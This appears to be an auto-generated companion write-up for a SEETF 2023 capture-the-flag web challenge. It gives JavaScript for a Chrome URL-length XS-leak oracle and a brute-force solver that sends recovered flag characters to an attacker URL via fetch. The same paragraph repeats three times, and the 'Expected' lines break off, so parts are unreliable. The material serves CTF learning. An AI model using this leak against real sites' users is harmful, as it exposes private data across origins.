# Mandatory Notes Challenge

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-42CDD8649F99EF56`
> Repository: Social-Engineering-Experts/SEETF-2023-Public
> Original path: challs/web/mandatory-notes-challenge/README.md
> Source: https://github.com/Social-Engineering-Experts/SEETF-2023-Public/blob/2588dd0358cb83c8e7c6eb63743c2fe90e35a5b1/challs/web/mandatory-notes-challenge/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** SEETF 2023 Public
**Difficulty:** 

## Description

We have credible intelligence that Sussy McSus, CEO of EvilCorp, a shady MultiNational Corporation, is using this note-taking app to store sensitive information. He is known to be in cahoots with the SEE-IA. Can you find out what he is up to? Note: the target page is http://mnc.web.seetf.sg:1337/.

## Concept

We have credible intelligence that Sussy McSus, CEO of EvilCorp, a shady MultiNational Corporation, is using this note-taking app to store sensitive information. He is known to be in cahoots with the SEE-IA. Can you find out what he is up to? Note: the target page is http://mnc.web.seetf.sg:1337/.

## Objective

Reproduce the documented solution for Mandatory Notes Challenge and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

docker

## Phases

### exploitation: Solution

Tested on Chrome Version 110.0.5481.77 (Official Build) (x86_64) Abusing Chrome's behavior when dealing with long URLs combined with URI fragments persisting across server redirects. I found this technique as an unintended solution to secrets from HackTM CTF 2023. This issue is currently pending a fix by Chromium so we may have to intentionally downgrade the Chrome version if it gets fixed before the CTF. If the note is found, the user is redirected to ?found=1#, otherwise they are redirected to

```javascript
const found = req.session.notes.filter(note => note.text.includes(query));

if (!found.length) {
    return res.redirect('/?found=0');
}
return res.redirect(`/?found=1#${btoa(JSON.stringify(found.map(note => note.id)))}`);
```

**Expected:** gives us two cases: 1.

### exploitation: Solution (command 2)

Tested on Chrome Version 110.0.5481.77 (Official Build) (x86_64) Abusing Chrome's behavior when dealing with long URLs combined with URI fragments persisting across server redirects. I found this technique as an unintended solution to secrets from HackTM CTF 2023. This issue is currently pending a fix by Chromium so we may have to intentionally downgrade the Chrome version if it gets fixed before the CTF. If the note is found, the user is redirected to ?found=1#, otherwise they are redirected to

```javascript
const leak = async (url) => {
    let w = window.open(url + "#" + "A".repeat(2 * 1024 * 1024 - url.length - 1));
    await sleep(800);
    try {
        // Page is still same-origin, so about:blank page loaded
        // The URL length limit was exceeded
        w.origin;
        await w.close();
        return 0;
    } catch {
        // The URL length limit was not exceeded, so note was found
        await w.close();
        return 1;
    }
}
```

**Expected:** gives us two cases: 1.

### exploitation: Solution (command 3)

Tested on Chrome Version 110.0.5481.77 (Official Build) (x86_64) Abusing Chrome's behavior when dealing with long URLs combined with URI fragments persisting across server redirects. I found this technique as an unintended solution to secrets from HackTM CTF 2023. This issue is currently pending a fix by Chromium so we may have to intentionally downgrade the Chrome version if it gets fixed before the CTF. If the note is found, the user is redirected to ?found=1#, otherwise they are redirected to

```javascript
const solve = async (char) => {
    // ?q=AAAA   redirects to
    // ?found=0  if note not found (so the URL is one character too long)
    // We can only check 4 characters at a time
    if (await leak(`http://chall?q=${flag.slice(-3) + char}`)) {
        await fetch(`${OUR_URL}?flag=${flag + char}`);
        return true;
    }
}
```

**Expected:** gives us two cases: 1.

## Source

- Repository: `Social-Engineering-Experts/SEETF-2023-Public`
- Path: `challs/web/mandatory-notes-challenge/README.md`
- Commit: `2588dd0358cb83c8e7c6eb63743c2fe90e35a5b1`
- URL: https://github.com/Social-Engineering-Experts/SEETF-2023-Public/blob/2588dd0358cb83c8e7c6eb63743c2fe90e35a5b1/challs/web/mandatory-notes-challenge/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
